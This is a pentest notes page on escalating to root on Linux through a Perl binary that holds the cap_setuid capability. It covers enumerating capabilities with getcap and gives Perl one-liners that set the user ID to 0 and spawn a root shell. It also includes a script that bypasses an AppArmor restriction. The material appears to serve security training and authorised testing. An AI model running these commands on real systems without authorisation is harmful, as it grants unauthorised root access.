---
title: "Perl Capabilities Abuse | Linux Privilege Escalation"
description: >-
  Capabilities (Perl) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: spinner
layout:
  title:
    visible: true
---

# Perl Capabilities

## What It Is

Linux capabilities split root privileges into granular rights that can be assigned to binaries. Dangerous capabilities such as `cap_setuid+ep`, `cap_dac_read_search+ep`, or file write capabilities can bypass normal user restrictions. This specific page focuses on **Capabilities (Perl)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
getcap -r / 2>/dev/null
```

## Examples
### Exploiting **capabilities** on Perl

{% embed url="https://gtfobins.github.io/gtfobins/perl/#capabilities" %}

List available **capabilities**:

```bash
getcap -r / 2>/dev/null
```

We note that `perl` has special permissions.

<figure><img src="../../.gitbook/assets/image (705).png" alt=""><figcaption></figcaption></figure>

**Execute a command as root**

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "whoami";'
```

We get **root**.

<figure><img src="../../.gitbook/assets/image (706).png" alt=""><figcaption></figcaption></figure>

### AppArmor Bypass

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash -p";'
```

<figure><img src="../../.gitbook/assets/image (707).png" alt=""><figcaption></figcaption></figure>

The `/usr/bin/perl` binary is restricted by **AppArmor**

<figure><img src="../../.gitbook/assets/image (708).png" alt=""><figcaption></figcaption></figure>

Use a known [AppArmor bug](https://bugs.launchpad.net/zope3/+bug/191143) to bypass the restriction by creating a script:

```basic
#!/usr/bin/perl
use POSIX qw(setuid);
POSIX::setuid(0);
exec "/bin/bash";
```

<figure><img src="../../.gitbook/assets/image (710).png" alt=""><figcaption></figcaption></figure>
